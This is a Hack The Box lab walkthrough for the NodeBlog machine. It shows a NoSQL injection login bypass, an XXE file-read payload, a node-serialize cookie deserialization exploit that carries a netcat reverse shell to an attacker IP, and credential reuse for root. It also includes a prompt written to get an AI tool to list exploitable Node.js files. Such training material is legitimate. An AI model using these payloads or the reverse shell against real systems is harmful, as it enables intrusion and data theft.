---
slug: nodeblog
name: NodeBlog
htb_id: yyy
os: Linux
difficulty: easy
release_date: 2026-12-16
summary: >
  NodeBlog is an easy Linux machine running a Node.js/Express web application on port 5000. Initial access involves an authentication bypass through NoSQL injection, an XXE vulnerability to read server.js, and insecure deserialization of the auth cookie using node-serialize to achieve RCE. Privilege escalation relies on reusing MongoDB credentials with sudo to obtain root access.
cves: [CVE-2017-5941]
tags:
  tech:    [nodejs, express, mongodb, xml]
  vuln:    [nosql-injection, xxe, deserialization, rce]
  recon:   [manual-recon, port-recon, service-enum, web-enum, directory-fuzzing, header-analysis]
  tools:   [nmap, ffuf, whatweb, curl, burpsuite, foxyproxy, netcat, node, mongo]
  privesc: [sudo, credential-reuse]
  post:    [tty-shell, flag-read]
---

# NodeBlog

## Overview

| Field | Value |
|---|---|
| **Platform** | Hack The Box |
| **Operating System** | Linux |
| **Difficulty** | Easy |
| **Initial Access Vector** | NoSQL injection in the login form → XXE through XML file upload → insecure deserialization of the `auth` cookie using `node-serialize` → RCE |
| **Credentials Obtained** | MongoDB credentials extracted from `db.users`; reused with `sudo` |
| **Privilege Escalation** | Reuse of the MongoDB password with `sudo su` |
| **Impact** | RCE as the application user, arbitrary file read, access to MongoDB, and root privileges |
| **Key Tools** | `nmap`, `ffuf`, `whatweb`, `curl`, Burp Suite, FoxyProxy, `node`, `netcat`, `mongo`/`mongosh` |


NodeBlog is a Linux machine running a Node.js/Express web application on port 5000, backed by MongoDB.

During enumeration, we identify the Express service and use directory fuzzing to discover the login and articles sections. Suspecting that the application uses MongoDB, we test for **NoSQL injection** with operators such as `$ne` in the login form. By changing the `Content-Type` header to `application/json`, we manage to bypass authentication and obtain a valid `auth` cookie.

Once authenticated, we gain access to additional functionality, including an XML file upload feature. By testing how the application processes XML containing external entities, we exploit an **XXE** vulnerability to read files from the server. This arbitrary file read allows us to retrieve `/opt/blog/server.js`, where we discover that the `auth` cookie is deserialized using `node-serialize`. By exploiting the insecure deserialization of functions (`_$$ND_FUNC$$_` + IIFE), we achieve **RCE** and obtain a reverse shell as the application user.

To escalate our privileges, we connect to the local MongoDB instance, enumerate the `blog` database, and extract credentials from `db.users`. We then verify that the password is also reused for the local account running `sudo`, which allows us to become **root** by executing `sudo su`.


## Reconnaissance

We start by running an `nmap` scan to identify the open ports:

```shell
echo [IP] > IP
export IP_TARGET=$(cat IP)
nmap -sS -n -Pn -vvv -p- --min-rate 5000 -oA scanTcpAllPorts $IP_TARGET
```

The parameters used are:

- `-sS`: performs a TCP SYN scan. It does not complete the TCP three-way handshake.
- `-n`: disables reverse DNS resolution.
- `-Pn`: skips host discovery and treats the target as online.
- `-vvv`: displays more detailed information during the scan.
- `-p-`: scans all TCP ports, from 1 to 65535.
- `--min-rate 5000`: attempts to maintain a sending rate of at least 5,000 packets per second.
- `-oA`: saves the results in normal, XML, and grepable formats.

![scanTcpAllPorts](../assets/scanTcpAllPorts.svg)

Next, we run a second scan to identify the services and retrieve information about their versions:

```bash
nmap -sCV -p22,5000 -oA scanTcpVersionPorts $IP_TARGET
```

- `-sV`: attempts to detect service versions.
- `-sC`: runs NSE scripts from the `default` category.
- `-oA`: saves the output in all three available formats.

![scanTcpVersionPorts](../assets/scanTcpVersionPorts.svg)

### Scan Results

| Port | Identified Service | Nmap Result | Exact Version? |
|-|-|-|-|
| 22 | SSH | OpenSSH 8.2p1 Ubuntu 4ubuntu0.3 | Yes |
| 5000 | HTTP | Node.js (Express middleware) | No |

The scan indicates that a web application running on port 5000 uses the lightweight Express framework (Express.js).

To confirm this, we can use `whatweb`, which comes preinstalled on Kali, or `curl` to send a request that retrieves only the response headers.

```bash
whatweb http://$IP_TARGET:5000/
curl -kIs "http://$IP_TARGET:5000/"
```

![whatweb-out](../assets/whatweb-p5000.svg)

![curl-headers](../assets/curl-headers.svg)

> The results point to the use of Express. This makes **MongoDB** a possible backend technology worth investigating, since the two are commonly used together. However, this is still only a hypothesis that we need to verify during enumeration.

On the website, we can see a login section and an articles section, but we do not have any credentials. Before attempting to bypass the login, we fuzz the `/` and `/articles` directories.

![web-1](../assets/web-1.png)

```bash
ffuf -ic -c -w '/usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt' -u "http://$IP_TARGET:5000/FUZZ"
ffuf -ic -c -w '/usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt' -u "http://$IP_TARGET:5000/articles/FUZZ"
```

We also look for hidden files using `.FUZZ`, aiming to find files such as `.git`, `.bak`, and others. We do not find any relevant results, so the next step is to test for a possible login bypass using SQL injection or NoSQL injection.

## Authentication Bypass (NoSQLi)

Since the scan identified Express, we consider MongoDB a possible backend technology and decide to test for NoSQL injection.

For this login bypass attempt, we use **operator injection** [1] with operators such as `$ne`, `$gt`, `$regex`, and `$in`.

### Burp Suite Setup (Optional)

To intercept and modify the login request, we need Burp Suite Community (or Professional) and the FoxyProxy browser extension. Let's walk through the setup.

1. In FoxyProxy, we create a profile and configure the `Title`, `Hostname`, and `Port` fields (for example, `127.0.0.1` and `8080`). Then we save the changes (`Save`).

![FoxyProxy-create-perfil](../assets/FoxyProxy.png)

2. We select the profile we just created (in my case, it is named **BurpSuite**).

![foxiproxy-select-perfil](../assets/foxy-proxy-created.png)

3. In Burp Suite, we open the `HTTP history` tab and select the request we want to modify.

![first-capture](../assets/BurpFirstCap.png)

4. In the lower panel, we can see the HTTP request and the server response. We right-click the request sent by our browser and select `Send to Repeater`, or press `Ctrl+R`.

5. In the `Repeater` tab, we can modify the HTTP request and send it to the server again.

![repeater-section](../assets/repeater-section.png)

We are now ready to intercept and manipulate HTTP requests using Burp Suite.

To **continue**, we capture the login request in Burp Suite and modify the `Content-Type` header, setting its value to `application/json` to indicate that the request body is encoded as JSON.

![headers-init](../assets/Burp-change-1.png)

```js
{"user": {"$ne":""}, "password": {"$ne": ""}}
```

![change-headers-json](../assets/Burp-json-send.png)

Here, we specify that the `user` field must not be equal (`$ne`) to `""`, and that the `password` field must not be equal to `""` either. Express's JSON middleware parses the request body and makes the resulting object available to the application code. The application then uses those values to build the query sent to MongoDB, where operators such as `$ne` are interpreted. The exact result depends on how the query is implemented on the server.

We could also try other operators that may allow us to construct valid conditions to bypass authentication, depending on the application's logic.

> Note:
> - `$ne` → not equal
> - `$gt` → greater than
> - `$regex` → regular expression (matches a regular expression)
> - `$in` → in (matches a value contained in a specified set)

> Note:
> NoSQL injection can also be performed using arrays, not just JSON. For example: `user[$ne]=fox&password[$ne]=fox` [2].
> As with JSON, we can use operators in this format as well.

We can see that the responses shown in the two screenshots are different. A change in `Content-Length` can serve as an additional indicator, although it is not conclusive evidence on its own. What matters is checking how the response changes and, in particular, whether the `Set-Cookie` header contains the `auth` cookie. Since the second attempt successfully bypasses the login, we copy that cookie and add it to our browser.

After reloading the website, we gain access to additional features, such as uploading a file and creating a new article.

![web-admin](../assets/web-admin-1.png)

## File Upload and XXE

At this point, we could test for XSS when creating a new article, but it does not appear to be a useful attack vector in this scenario because we have not identified another user who would view the content. Another option is to test the file upload functionality by submitting an invalid file through the `UPLOAD` option. When we try to upload a file with an arbitrary extension, the response is:

![xxe-1](../assets/xxe-web-1.png)

As we can see from the response, the application only allows XML files with a specific structure.

We upload the following content:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<post>
	<title>testing</title>
	<description>test description</description>
	<markdown>test md</markdown>
</post>
```

![xxe-2](../assets/xxe-web-2.png)

The response shows that the submitted XML tags are reflected on the website. This observation confirms that the application processes XML content, but it does not, by itself, prove that an XXE vulnerability exists. To test for one, we create an XML document that declares an external entity and attempt to make the parser resolve it so we can read an internal file [4].

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY file SYSTEM "file:///etc/passwd">]>
<post>
	<title>testing</title>
	<description>test description</description>
	<markdown>&file;</markdown>
</post>
```

![xxe-3](../assets/xxe-web-3.png)

We achieve arbitrary file read through XXE. This is not a classic LFI, although the impact may be similar. We can now look for files containing sensitive information, taking into account the technologies identified earlier (Express and Node.js). To gather more context, we can also trigger an error during authentication and check whether the response reveals information about the application.

![xxe-4](../assets/xxe-web-4.png)

We notice that the web application is located in `/opt/blog`, so let's try reading files from that directory.

```txt
config.json
secret.json
app.js
index.js
server.js
```

You can search for lists of sensitive files using your favorite search engine, or ask an AI tool to generate one.

```txt
Act as a senior offensive security researcher and penetration tester specializing in Node.js and Express environments deployed on Linux servers (such as /var/www/...).

I need a comprehensive list, without superficial summaries, of ALL sensitive or potentially exploitable files, directories, artifacts, and packages commonly found inside a Node.js/Express application directory in production or development environments.

Organize your answer into the following detailed categories:
1. Configuration files, secrets, tokens, and environment variables (including hidden or backup variants).
2. Critical packages inside `node_modules/` whose mere presence may reveal serious attack vectors (e.g., `node-serialize`, `vm2`, and libraries vulnerable to Prototype Pollution, SSTI, RCE, Path Traversal, etc.). Briefly describe each relevant attack vector.
3. State files, on-disk sessions, memory dumps (heap dumps), caches, and temporary files generated by Express middleware.
4. Build, transpilation, debugging, and source map artifacts (TypeScript, Webpack, Vite, V8).
5. Infrastructure files, process managers, containers, and CI/CD configuration (PM2, Docker, GitHub Actions, Nginx, etc.).
6. Express internals, template engines, ORMs, and leftover files from editors or version control (`.git`, `.npmrc`, etc.).

For each item, provide:
- The exact file or directory path/name.
- What sensitive information it contains or why it may be dangerous if exposed or read through Path Traversal / LFI / a misconfigured `express.static` setup.

Do not omit real-world examples or limit the answer to obvious cases. I want a comprehensive, professional-level reference guide.
```

The file we are able to read is `server.js` in `/opt/blog/server.js`.

![xxe-5](../assets/xxe-web-5.png)

## Code Analysis

### Insecure Deserialization in node-serialize

In `server.js`, we can see that `node-serialize` is used to deserialize the cookie, as shown in the following code.

![serialize-1](../assets/serialize-web-1.png)

1. The script loads the `require('node-serialize')` module.
2. The `authenticated` function deserializes the `c` parameter using `serialize.unserialize`.
3. This function is called by the `app.get` route defined for the root directory (`/`).
4. The `authenticated` function is invoked with `req.cookies.auth` as its argument, meaning it receives the cookie whose name is `auth`.
5. We control the value of this cookie.
6. According to [5] and [6], we can achieve remote code execution (RCE) because this version of `node-serialize` reconstructs serialized functions identified by the `_$$ND_FUNC$$_` prefix through dynamic evaluation.
7. Finally, we build the JSON object using the `_$$ND_FUNC$$_` prefix and append `()` to invoke the function during deserialization. We then URL-encode the cookie value and add it to the browser. When the server deserializes the cookie, the function is executed.

Now let's put this idea into practice. First, let's look at the structure of the cookie.

![serialize-2](../assets/serialize-web-2.png)

After decoding it, we get:

```json
{"user":{"$ne":""},"sign":"4b7029c2a4ed7527255315fc356bf082"}
```

Next, we create our payload based on step 7, using the following script [5].

```js
var y = {rce: function () {require("child_process").exec("rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.14.109 1234 >/tmp/f")}}

var serialize = require("node-serialize")
var payload_serialized = serialize.serialize(y)
console.log("Serialized: \n" + payload_serialized)
```

> Remember to replace `10.10.14.109` with your attacker machine's IP address.

We run the script with `node serializePayload.js`, and it returns:

```txt
Serialized: 
{"rce":"_$$ND_FUNC$$_function () {require(\"child_process\").exec(\"rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.14.109 1234 >/tmp/f\")}"}
```

We append `()` to the end of the function to invoke it as an immediately invoked function expression (IIFE) during the dynamic evaluation (`eval`) performed by the library. The resulting payload is:

```json
{"rce":"_$$ND_FUNC$$_function () {require(\"child_process\").exec(\"rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.14.109 1234 >/tmp/f\")}()"}
```

We URL-encode the value and add it to the browser.

![serialize-3](../assets/serialize-web-3.png)

On our machine, we start a listener:

```bash
nc -lvnp 1234
```

We then obtain a shell.

## TTY Upgrade

The initial reverse shell does not provide all the features of an interactive terminal. We therefore upgrade the TTY to make it easier to work with and enable features such as proper input handling and signal processing.

1. Run the following command in the shell we obtained:

```shell
script /dev/null -c bash
```

![shell-tty-1](../assets/shell-tty-1.png)

2. Suspend the process running the shell by pressing `Ctrl+Z`.

![shell-tty-2](../assets/shell-tty-2.png)

3. In our attacker terminal, run the following command to disable local echo, switch the terminal to *raw* mode, and bring the session back to the foreground. (Note: because we used `Ctrl+Z`, you will not see what you type until you press `Enter`.)

```shell
stty raw -echo; fg
```

4. Once the session is back, reset the terminal settings and set the terminal type to `xterm` to enable special keys and screen clearing (`Ctrl+L`):

```shell
reset xterm
```

![shell-tty-3](../assets/shell-tty-3.png)

5. Set `bash` as the default shell by exporting the corresponding environment variable:

```bash
export SHELL=/bin/bash
export TERM=xterm
```

![shell-tty-4](../assets/shell-tty-4.png)

6. Finally, match the dimensions of our remote shell to those of our local terminal. Run `stty size` in our local terminal and use the resulting values in the following command on the target shell:

```bash
stty rows 50 cols 236
```

## Retrieving the User Flag

When we try to read the flag at `/home/admin/user.txt`, we encounter a permissions error.

1. We check the permissions on `admin`'s home directory:

```shell
ls -ld /home/admin
```

We notice that the owner (`admin`) does not have the execute (`x`) permission, which is required on Linux to traverse a directory and access its contents.

2. We add execute permission for the owner:

```shell
chmod u+x /home/admin
```

3. Finally, we access the directory and read the flag:

```shell
cat /home/admin/user.txt
```

---

## Privilege Escalation

Since we have identified that the application uses MongoDB, we can try connecting to the local instance through an interactive shell, using `mongosh` or `mongo` on older installations. In this case, we use `mongo`.

We can use the following commands to look for users, passwords, secrets, API keys, and other sensitive data:

```mongo
show dbs
use blog
show collections
db.users.find()
```

![privesc-1](../assets/privesc.png)

We try the password we found to check whether it is also reused for the local account running `sudo`. Remember that `sudo` authenticates the system user executing the command; it does not validate credentials directly against MongoDB.

```bash
sudo -l
```

![privesc-2](../assets/privesc-2.png)

The output of `sudo -l` shows which commands our user can run with elevated privileges. In this case, the reused password and the available permissions allow us to run `sudo su` and switch to `root`. Pwned!

---

## Post-Exploitation

Once we have root access, we should:

- Read the root flag at `/root/root.txt` and document the evidence.
- Review users, groups, and active services to understand the machine's environment.
- Remove temporary files created during exploitation (`/tmp/f`) and any uploaded XML files or payloads.
- Check whether any persistence mechanisms or scheduled tasks may have been affected.
- Record the MongoDB credentials and their reuse as the main privilege escalation finding.

## Lessons Learned

- NoSQL injection is not limited to string-based payloads. Operators such as `$ne`, `$gt`, `$regex`, and `$in` can allow authentication bypass when an application incorporates user-controlled data into MongoDB queries without properly validating it.
- XML upload functionality should have external entity processing disabled. An XXE vulnerability can lead to arbitrary file disclosure.
- `node-serialize` is dangerous when `unserialize` is used on user-controlled data: serialized functions containing `_$$ND_FUNC$$_` can be executed through `eval`.
- Reusing MongoDB credentials for `sudo` demonstrates why passwords should not be shared across services.
- TTY handling is essential for working comfortably after obtaining a reverse shell.

---

## References

[1] [NoSQL injection](https://hacktricks.wiki/es/pentesting-web/nosql-injection.html?highlight=nosql#nosql-injection)
[2] [NoSQL injection list](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/NoSQL%20Injection)
[3] [Getting rid of pre and post conditions in NoSQL injections](https://sensepost.com/blog/2025/getting-rid-of-pre-and-post-conditions-in-nosql-injections/)
[4] [XXE](https://hacktricks.wiki/es/pentesting-web/xxe-xee-xml-external-entity.html?highlight=xml#xxe---xee---entidad-externa-xml)
[5] [node-serialize](https://hacktricks.wiki/es/pentesting-web/deserialization/index.html?highlight=deserializ#node-serialize)
[6] [Exploiting Node.js deserialization bug for Remote Code Execution](https://opsecx.com/blog/exploiting-node-js-deserialization-bug-for-remote-code-execution)
[7] [NoSQL Injection](https://portswigger.net/web-security/nosql-injection)
